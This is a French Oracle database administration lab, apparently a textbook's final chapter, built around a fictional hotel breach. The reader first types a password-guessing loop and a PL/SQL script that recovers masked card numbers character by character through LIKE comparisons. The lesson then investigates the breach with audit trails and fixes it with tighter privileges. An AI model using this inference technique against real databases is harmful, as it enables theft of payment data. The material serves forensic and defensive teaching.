## TP final : la nuit où quelqu'un a lu les cartes

Il est 3 h 12. Votre téléphone vibre sur la table de nuit. C'est Odile, et elle ne dit même pas bonjour :

« L'alarme de la base a sonné. Des centaines de fois. Karim vient de m'appeler. Dites-moi que c'est une panne. »

Ce n'est pas une panne.

Dans un bon vieil épisode de *Columbo*, on voit le crime d'abord, et l'enquête ensuite. Nous allons faire pareil : vous jouerez le voleur pendant une minute, puis vous passerez le reste du chapitre à le démasquer. Le plaisir n'est pas de deviner *qui*, mais de **prouver** *comment*.

### Le crime

Quelqu'un est assis devant `PC-ADMIN`. Il connaît un vieux mot de passe de Lucie, celui d'il y a deux ans : `Renne-Rouge-24`. Il se dit qu'une comptable pressée n'a sûrement changé que la fin…

Ouvrez `PC-ADMIN`, et tapez ce qu'il a tapé :

```console
user@pc-admin:~$ cat > vol.sql <<'FIN'
SET SERVEROUTPUT ON FEEDBACK OFF
DECLARE
  devine VARCHAR2(19);
  trouve NUMBER;
BEGIN
  FOR victime IN (SELECT nom FROM hotel.clients WHERE nom LIKE 'A%' OR nom LIKE 'P%') LOOP
    devine := '';
    WHILE NVL(LENGTH(devine), 0) < 19 LOOP
      FOR essai IN 1 .. 11 LOOP
        SELECT COUNT(*) INTO trouve FROM hotel.clients
        WHERE nom = victime.nom AND carte LIKE devine || SUBSTR('0123456789-', essai, 1) || '%';
        IF trouve = 1 THEN
          devine := devine || SUBSTR('0123456789-', essai, 1);
          EXIT;
        END IF;
      END LOOP;
    END LOOP;
    DBMS_OUTPUT.PUT_LINE(victime.nom || ' ' || devine);
  END LOOP;
END;
/
EXEC hotel.encaisser(4)
EXIT
FIN
user@pc-admin:~$ for annee in 24 25 26; do
  sqlplus -s -L lucie/"Renne-Rouge-$annee"@//192.168.60.10:1521/ORCL @vol.sql | grep --color=never -v '^ERROR'
done
ORA-01017: invalid username/password; logon denied

SP2-0751: Unable to connect to Oracle.  Exiting SQL*Plus
ORA-01017: invalid username/password; logon denied

SP2-0751: Unable to connect to Oracle.  Exiting SQL*Plus
Anne Dupin 4970-1012-3456-7890
Paul Roche 4970-2023-4567-8901
```

Prenez le temps de lire, c'est instructif. La boucle du bas essaie 24, puis 25, puis 26. Deux refus, et la porte s'ouvre.

Et pourtant, Lucie ne voit pas les cartes ! Depuis le chapitre 33, un masque les recouvre. Alors le voleur ne demande pas à *voir* la carte. Il joue aux devinettes : « La carte de Mme Dupin commence-t-elle par 0 ? par 1 ? par 2 ? » La base ne montre rien, mais elle répond honnêtement **oui** ou **non**. Dix-neuf caractères plus tard, il a tout.

Pour finir, il coche la facture 4 comme payée. Un petit cadeau à quelqu'un, sans doute.

::: error
**Le masque cache la valeur affichée, pas la valeur comparée.** Le chapitre 33 vous avait prévenu. Voilà ce que cela donne pour de vrai.
:::

### Le sujet

Oubliez ce que vous venez de taper. Il est 3 h 15, vous êtes en pyjama, et vous ne savez rien. (Vos écrans, eux, afficheront l'heure de votre machine, et ce livre celle de la nôtre : le voleur est passé à 8 h 05. Jouez le jeu, lisez « 3 h ».) Odile a besoin de réponses, dans cet ordre :

1. Que faut-il sauver **avant** de toucher à quoi que ce soit ?
2. Quel compte, depuis quelle machine, à quelle heure ?
3. Qu'est-ce qui a été lu ? Quels clients faut-il prévenir ?
4. Quelque chose a-t-il été modifié ?
5. Peut-on croire la piste d'audit ?
6. Arrêtez l'hémorragie.
7. Trouvez la vraie cause, réparez, et prouvez que le même script ne marche plus.

Tout ce qu'il vous faut se trouve dans les parties 5 à 7. Un indice pour la troisième question : la piste ne garde pas seulement le texte des requêtes. Allez, à vous !

### Correction

#### 1. Geler la scène

Le premier réflexe est de verrouiller, couper, redémarrer. Mauvaise idée ! Un policier qui entre dans la pièce ne commence pas par passer l'aspirateur.

On copie d'abord les preuves, et on prend leurs empreintes :

```console
oracle@srv-ora:~$ mkdir -p ~/enquete && cd ~/enquete
oracle@srv-ora:~/enquete$ cp /u01/app/oracle/diag/tnslsnr/srv-ora/listener/trace/listener.log .
oracle@srv-ora:~/enquete$ cat > piste.sql <<'FIN'
SET MARKUP CSV ON
SET FEEDBACK OFF TERMOUT OFF
SPOOL piste.csv
SELECT event_timestamp, dbusername, os_username, userhost, action_name, object_name, return_code, sql_text, sql_binds
FROM unified_audit_trail ORDER BY event_timestamp;
SPOOL OFF
EXIT
FIN
oracle@srv-ora:~/enquete$ sqlplus -s / as sysdba @piste.sql
oracle@srv-ora:~/enquete$ sha256sum listener.log piste.csv | tee empreintes.txt
fe919e92eca9f9c9ae931537881f72aa51820b18e3718c96efd5fdfd3831f965  listener.log
9c63828fd4d126bf5379b3cdfa1ea0f9136b070059bba07484a7e6b88ad5f211  piste.csv
oracle@srv-ora:~/enquete$ wc -l piste.csv
672 piste.csv
```

`SET MARKUP CSV ON` demande à SQL\*Plus de sortir du CSV, un format que n'importe quel tableur sait ouvrir. L'avocat de l'hôtel vous remerciera.

::: question
**À quoi sert `sha256sum` ?**

À calculer une empreinte du fichier. Changez une seule lettre, et l'empreinte devient méconnaissable. Notez ces deux lignes sur un papier, faites-les signer par Odile, et personne ne pourra prétendre plus tard que vous avez arrangé les preuves.
:::

#### 2. Qui, d'où, quand ?

Commençons par les portes. Qui s'est présenté depuis un poste inhabituel ?

```sqlplus
SQL> SET LINESIZE 100 PAGESIZE 60
SQL> COLUMN heure FORMAT a5
SQL> COLUMN dbusername FORMAT a10
SQL> COLUMN userhost FORMAT a10
SQL> COLUMN action_name FORMAT a12
SQL> COLUMN object_name FORMAT a16
SQL> COLUMN sql_text FORMAT a50 WORD_WRAPPED
SQL> COLUMN politiques FORMAT a34 WORD_WRAPPED
SQL> COLUMN os_username FORMAT a8
SQL> SELECT TO_CHAR(event_timestamp, 'HH24:MI') AS heure, dbusername, os_username, userhost, return_code
  2  FROM unified_audit_trail
  3  WHERE action_name = 'LOGON' AND userhost = 'pc-admin' AND event_timestamp > SYSTIMESTAMP - INTERVAL '1' HOUR
  4  ORDER BY event_timestamp;

HEURE DBUSERNAME OS_USERN USERHOST   RETURN_CODE
----- ---------- -------- ---------- -----------
08:05 LUCIE      user     pc-admin          1017
08:05 LUCIE      user     pc-admin          1017
```

Deux codes `1017`, mauvais mot de passe, à la suite. Les connexions réussies ne sont pas dans cette liste, car notre politique du chapitre 41 ne note que les échecs. Mais la suite de la piste parle pour elles. Et le journal du listener, lui, note tous ceux qui frappent :

```console
root@srv-ora:~# grep --color=never 'HOST=pc-admin' ~oracle/enquete/listener.log | tail -n 3 | cut -c1-150
28-DEC-2026 08:05:21 * (CONNECT_DATA=(SERVICE_NAME=ORCL)(CID=(PROGRAM=sqlplus)(HOST=pc-admin)(USER=user))) * (ADDRESS=(PROTOCOL=tcp)(HOST=192.168.60.1
28-DEC-2026 08:05:21 * (CONNECT_DATA=(SERVICE_NAME=ORCL)(CID=(PROGRAM=sqlplus)(HOST=pc-admin)(USER=user))) * (ADDRESS=(PROTOCOL=tcp)(HOST=192.168.60.1
28-DEC-2026 08:05:22 * (CONNECT_DATA=(SERVICE_NAME=ORCL)(CID=(PROGRAM=sqlplus)(HOST=pc-admin)(USER=user))) * (ADDRESS=(PROTOCOL=tcp)(HOST=192.168.60.1
```

Trois visites : deux refusées, puis une troisième. L'adresse est `192.168.60.100`, la machine s'appelle `pc-admin`.

Relisez ce nom. `PC-ADMIN`. C'est **votre** ordinateur.

::: question
**Mais je dormais !**

Je vous crois. La base aussi, d'ailleurs : elle n'accuse personne. Elle dit « le compte de Lucie, depuis le poste `pc-admin`, sous l'utilisateur `user` ». Un compte, une machine, une heure. **Jamais un visage.** Le visage, il faut le chercher ailleurs : badge, caméra, registre. Nous y reviendrons.
:::

#### 3. Qu'est-ce qui a été lu ?

Rassemblons les requêtes de cette visite par texte :

```sqlplus
SQL> SET LINESIZE 100 PAGESIZE 60
SQL> COLUMN heure FORMAT a5
SQL> COLUMN dbusername FORMAT a10
SQL> COLUMN userhost FORMAT a10
SQL> COLUMN action_name FORMAT a12
SQL> COLUMN object_name FORMAT a16
SQL> COLUMN sql_text FORMAT a50 WORD_WRAPPED
SQL> COLUMN politiques FORMAT a34 WORD_WRAPPED
SQL> SELECT sql_text, COUNT(*) AS fois
  2  FROM (SELECT TO_CHAR(sql_text) AS sql_text FROM unified_audit_trail
  3        WHERE dbusername = 'LUCIE' AND userhost = 'pc-admin' AND action_name = 'SELECT')
  4  GROUP BY sql_text;

SQL_TEXT                                                 FOIS
-------------------------------------------------- ----------
SELECT NOM FROM HOTEL.CLIENTS WHERE NOM LIKE 'A%'           1
OR NOM LIKE 'P%'

SELECT COUNT(*) FROM HOTEL.CLIENTS WHERE NOM = :B3        231
AND CARTE LIKE :B2 || SUBSTR('0123456789-', :B1 ,
1) || '%'
```

La même question, posée 231 fois. Aucune comptable au monde ne travaille comme cela.

Le texte contient `:B1`, `:B2`, `:B3`. Vous les reconnaissez ? Ce sont des variables. Oracle transforme ainsi les requêtes écrites dans un bloc PL/SQL, et range les valeurs à part, dans `SQL_BINDS`. C'est là que se cache toute l'histoire :

```sqlplus
SQL> SET LINESIZE 100 PAGESIZE 60
SQL> COLUMN sql_binds FORMAT a70
SQL> SELECT sql_binds FROM unified_audit_trail
  2  WHERE dbusername = 'LUCIE' AND userhost = 'pc-admin' AND sql_binds LIKE '%Dupin%'
  3  ORDER BY entry_id DESC FETCH FIRST 5 ROWS ONLY;

SQL_BINDS
----------------------------------------------------------------------
 #1(10):Anne Dupin #2(18):4970-1012-3456-789 #3(1):1
 #1(10):Anne Dupin #2(17):4970-1012-3456-78 #3(2):10
 #1(10):Anne Dupin #2(17):4970-1012-3456-78 #3(1):9
 #1(10):Anne Dupin #2(17):4970-1012-3456-78 #3(1):8
 #1(10):Anne Dupin #2(17):4970-1012-3456-78 #3(1):7
```

À lire de bas en haut, puisque nous avons demandé la fin d'abord. `#1` est le nom, `#2` ce que le voleur connaît déjà, `#3` le numéro du caractère qu'il essaie. On le voit reconstituer la carte **chiffre par chiffre**. C'est presque un film.

Il nous faut maintenant la liste des victimes. Le texte entre `:` et `#2` est le nom ; le nombre entre parenthèses, la longueur de ce qui est déjà deviné :

```sqlplus
SQL> COLUMN victime FORMAT a20
SQL> SELECT REGEXP_SUBSTR(TO_CHAR(sql_binds), ':([^#]+) #2', 1, 1, NULL, 1) AS victime,
  2         COUNT(*) AS essais,
  3         MAX(TO_NUMBER(REGEXP_SUBSTR(TO_CHAR(sql_binds), '#2.([0-9]+)', 1, 1, NULL, 1))) AS chiffres_connus
  4  FROM unified_audit_trail
  5  WHERE dbusername = 'LUCIE' AND userhost = 'pc-admin' AND sql_binds IS NOT NULL
  6  GROUP BY REGEXP_SUBSTR(TO_CHAR(sql_binds), ':([^#]+) #2', 1, 1, NULL, 1);

VICTIME                  ESSAIS CHIFFRES_CONNUS
-------------------- ---------- ---------------
Anne Dupin                  115              18
Paul Roche                  116              18
```

Une carte fait dix-neuf caractères, tirets compris. Il en connaissait dix-huit au dernier essai, et le dernier essai fut le bon. Deux clients, deux cartes **entières** : Anne Dupin et Paul Roche. Les autres n'ont pas été touchés.

::: remember
Mesurez la valeur de cette réponse. Sans la piste, il aurait fallu écrire à *tous* les clients de l'hôtel. Avec elle, on écrit à deux personnes, et on sait quoi leur dire.
:::

::: warning
La piste contient donc, elle aussi, des morceaux de cartes ! Votre `piste.csv` est aussi sensible que la table des clients. Il ne part pas en pièce jointe d'un courriel.
:::

#### 4. Qu'est-ce qui a été modifié ?

La politique ne surveillait que les lectures. Heureusement, Oracle garde un moment les anciennes versions des lignes. `VERSIONS BETWEEN` les fait défiler :

```sqlplus
SQL> SET LINESIZE 100
SQL> COLUMN quand FORMAT a10
SQL> SELECT facture_id, payee, versions_operation AS op, TO_CHAR(versions_starttime, 'HH24:MI:SS') AS quand
  2  FROM hotel.factures VERSIONS BETWEEN SCN MINVALUE AND MAXVALUE
  3  WHERE facture_id = 4
  4  ORDER BY versions_startscn NULLS FIRST;

FACTURE_ID P O QUAND
---------- - - ----------
         4 N
         4 O U 08:05:23
```

`N`, puis un `U` comme `UPDATE`, puis `O`. L'heure est celle de la visite. La facture 4 n'a jamais été payée.

::: info
Ces versions viennent de l'espace `UNDO` du chapitre 11, et elles s'effacent avec le temps. Voilà une question à poser dans la première heure, pas la semaine suivante.
:::

#### 5. Peut-on croire la piste ?

Un voleur qui serait passé `SYSDBA` aurait pu faire le ménage. Comptons les lectures du compte de Lucie dans la base :

```sqlplus
SQL> SELECT COUNT(*) FROM unified_audit_trail
  2  WHERE dbusername = 'LUCIE' AND userhost = 'pc-admin' AND action_name = 'SELECT';

  COUNT(*)
----------
       232
```

Puis dans le double, sur `SRV-COFFRE`, une machine que le voleur n'a pas pu atteindre :

```console
root@srv-coffre:~# grep --color=never 'DBUSER:"LUCIE"' /var/log/audit-oracle.log | grep -c 'ACTION:"3"'
232
```

Le même nombre des deux côtés. Personne n'a effacé de ligne. Le chapitre 43 vient de se rembourser en une commande.

#### 6. Arrêter l'hémorragie

Les preuves sont à l'abri. *Maintenant*, on ferme :

```sqlplus
SQL> ALTER USER lucie ACCOUNT LOCK;

User altered.

SQL> COLUMN username FORMAT a10
SQL> COLUMN machine FORMAT a12
SQL> SELECT sid, serial#, username, machine FROM v$session WHERE username = 'LUCIE';

no rows selected
```

Verrouiller un compte n'expulse pas une session déjà ouverte. C'est pourquoi on regarde aussitôt `V$SESSION`. S'il restait une ligne, on la couperait avec `ALTER SYSTEM KILL SESSION 'sid,serial#' IMMEDIATE`. Ici, il est parti.

#### 7. La vraie cause

« Le mot de passe était mauvais. » C'est vrai, mais c'est la réponse facile. Demandez-vous plutôt : pourquoi le mot de passe d'une comptable suffit-il à ouvrir les cartes bancaires ?

```sqlplus
SQL> SET LINESIZE 100
SQL> COLUMN grantee FORMAT a14
SQL> COLUMN table_name FORMAT a20
SQL> COLUMN column_name FORMAT a12
SQL> SELECT p.grantee, p.table_name, p.privilege
  2  FROM dba_tab_privs p JOIN dba_tab_columns c ON c.owner = p.owner AND c.table_name = p.table_name
  3  WHERE p.owner = 'HOTEL' AND c.column_name = 'CARTE' AND p.privilege = 'SELECT'
  4  ORDER BY 1, 2;

GRANTEE        TABLE_NAME           PRIVILEGE
-------------- -------------------- ----------------------------------------
APPLI          CLIENTS              SELECT
COMPTABILITE   CLIENTS              SELECT
RECEPTION      CLIENTS_RECEPTION    SELECT
```

Trois bénéficiaires. L'application encaisse, elle a besoin de la carte. Mais la comptabilité ? Elle suit des factures. Et la réception ? Quand Karim a besoin d'une carte, le client la lui tend.

Nous avions posé un masque sur une donnée dont ces gens **n'avaient pas besoin**. Le meilleur masque, c'est l'absence :

```sqlplus
SQL> CREATE VIEW hotel.clients_compta AS
  2    SELECT client_id, nom, courriel FROM hotel.clients;

View created.

SQL> GRANT SELECT ON hotel.clients_compta TO comptabilite;

Grant succeeded.

SQL> REVOKE SELECT ON hotel.clients FROM comptabilite;

Revoke succeeded.

SQL> CREATE OR REPLACE VIEW hotel.clients_reception AS
  2    SELECT client_id, nom, courriel FROM hotel.clients;

View created.
```

Plus de colonne `CARTE`, donc plus rien à deviner. Rendons son compte à Lucie, avec une phrase de passe qu'elle retiendra et qui ne se termine pas par une année :

```sqlplus
SQL> ALTER USER lucie IDENTIFIED BY "mes vaches broutent du basilic" ACCOUNT UNLOCK;

User altered.
```

Passons au test qui compte. Imaginons le pire : le voleur apprend même cette nouvelle phrase. Il relance son script :

```console
user@pc-admin:~$ sqlplus -s -L 'lucie/"mes vaches broutent du basilic"'@//192.168.60.10:1521/ORCL @vol.sql | head -n 12
  FOR victime IN (SELECT nom FROM hotel.clients WHERE nom LIKE 'A%' OR nom LIKE 'P%') LOOP
                                        *
ERROR at line 5:
ORA-06550: line 5, column 41:
PL/SQL: ORA-00942: table or view does not exist
ORA-06550: line 5, column 19:
PL/SQL: SQL Statement ignored
ORA-06550: line 9, column 48:
PL/SQL: ORA-00942: table or view does not exist
ORA-06550: line 9, column 9:
PL/SQL: SQL Statement ignored
```

`ORA-00942`. Il a la clé, et la pièce a disparu. Lucie, elle, travaille normalement :

```sqlplus
SQL> CONNECT lucie/"mes vaches broutent du basilic"
Connected.
SQL> SELECT nom, courriel FROM hotel.clients_compta WHERE client_id = 1;

NOM                  COURRIEL
-------------------- ----------------------------
Anne Dupin           xxxx@exemple.fr

SQL> SELECT facture_id, montant FROM hotel.factures_a_payer;

FACTURE_ID    MONTANT
---------- ----------
         5        392
         6        136
```

Reste la facture 4, que l'on remet comme avant, après accord de Lucie :

```sqlplus
SQL> SELECT facture_id, payee FROM hotel.factures WHERE facture_id = 4;

FACTURE_ID P
---------- -
         4 O

SQL> UPDATE hotel.factures SET payee = 'N' WHERE facture_id = 4;

1 row updated.

SQL> COMMIT;

Commit complete.
```

::: remember
**Un mot de passe volé, cela arrivera encore.** On ne construit pas une défense sur l'espoir que non. On fait en sorte que chaque compte, une fois volé, vaille le moins possible.
:::

### Et l'alarme ?

Elle a parfaitement marché. Elle a sonné plus de deux cents fois :

```sqlplus
SQL> COLUMN qui FORMAT a10
SQL> SELECT TO_CHAR(quand, 'HH24:MI') AS minute, qui, COUNT(*) AS sonneries
  2  FROM hotel.alertes
  3  GROUP BY TO_CHAR(quand, 'HH24:MI'), qui
  4  HAVING COUNT(*) > 20;

MINUT QUI         SONNERIES
----- ---------- ----------
08:05 LUCIE             233
```

Le problème est qu'elle a sonné… dans une table. C'est Karim, qui jetait un œil à l'écran par ennui, qui a prévenu Odile. Une alarme que personne n'entend est une décoration.

Vous savez déjà réparer cela : cette requête, planifiée toutes les cinq minutes avec le chapitre 15, et un message à la personne d'astreinte dès qu'elle rend une ligne. Remarquez le `HAVING COUNT(*) > 20` : on ne réveille personne pour une carte regardée, on réveille quelqu'un pour vingt.

### Le compte rendu

Comme au chapitre 36, une page suffit. Cette fois, regardez la différence :

- **Que s'est-il passé ?** Le compte de Lucie a été utilisé depuis `PC-ADMIN`, après deux essais de mot de passe ratés. Un script a reconstitué deux numéros de carte et marqué une facture comme payée.
- **Qui est touché ?** Anne Dupin et Paul Roche. Personne d'autre. La piste le montre, et son double le confirme.
- **Qu'avons-nous fait ?** Preuves copiées et scellées, compte coupé, accès aux cartes retiré, facture rétablie, attaque rejouée sans succès.
- **Que reste-t-il à faire ?** La banque doit bloquer deux cartes ce matin. Les deux clients doivent être appelés, par une vraie voix. Et la direction doit prévenir l'autorité de protection des données : les 72 heures courent depuis cette nuit.

Au chapitre 36, nous avions dû écrire : « nous ne savons pas qui a lu quoi ». Cette phrase a disparu. C'est tout ce que la partie 7 vous a apporté, et c'est énorme.

### Encore une petite chose…

Columbo s'arrête toujours sur le pas de la porte.

Vous descendez à la réception, et vous demandez à Karim le registre de nuit. À 3 h 02, une ligne : « Tom, l'ancien stagiaire. Venu chercher son parapluie. »

« Il pleuvait ? », demandez-vous.

Karim réfléchit. « Non. »

Votre bureau était ouvert. Votre poste aussi : la veille, vous étiez parti sans verrouiller l'écran. Quarante-quatre chapitres de chiffrement, de rôles et de politiques d'audit, et il a suffi d'une chaise vide.

Que Tom soit coupable, c'est à la police de le dire, pas à vous ni à la base. Mais dès ce soir, prenez une habitude qui ne coûte rien : `Windows + L` ou `Ctrl + Alt + L`. Puis levez-vous.

### Pour aller plus loin

- La politique ne note que les connexions ratées. Ajoutez-lui les réussies pour les comptes du personnel. Quel volume cela représente-t-il en une journée ?
- Écrivez la requête qui aurait trouvé ce voleur : deux échecs `1017`, puis des lectures du même compte dans la minute.
- Lucie n'a aucune raison de se connecter depuis `PC-ADMIN`. Avec le déclencheur de connexion du chapitre 32, limitez chaque compte à sa machine.
- La vue `HOTEL.CLIENTS_RECEPTION` a perdu sa carte. Un écran de la réception l'affichait-il ? Prévenez Karim *avant* qu'il ne vous appelle.

### En résumé

| Vous cherchez… | Regardez… |
|----------------|-----------|
| les tentatives ratées | `UNIFIED_AUDIT_TRAIL`, `RETURN_CODE = 1017` |
| tous ceux qui ont frappé | `listener.log` |
| ce qui a été demandé, et avec quelles valeurs | `SQL_TEXT` et `SQL_BINDS` |
| ce qu'une ligne valait avant | `VERSIONS BETWEEN SCN MINVALUE AND MAXVALUE` |
| si la piste est intacte | son double, sur une autre machine |
| qui est encore là | `V$SESSION` |
| qui peut lire une colonne | `DBA_TAB_PRIVS` croisée avec `DBA_TAB_COLUMNS` |

### Vous voilà administrateur

Au premier chapitre, vous demandiez ce qu'était une instance. Cette nuit, vous avez mené une enquête en pyjama, sans rien casser, et vous avez donné à votre directrice des réponses plutôt que des excuses.

Vous n'avez pas retenu toutes les commandes, et ce n'est pas grave : personne ne les retient. Retenez les réflexes. Donner le moins possible. Suivre la donnée, pas la table. Noter ce qui se passe, et ranger la note ailleurs. Essayer avant de croire. Et sauvegarder, toujours.

L'Hôtel des Trois Sapins est entre de bonnes mains. Odile vous attend en bas avec un chocolat chaud. Bravo, et bonne nuit !
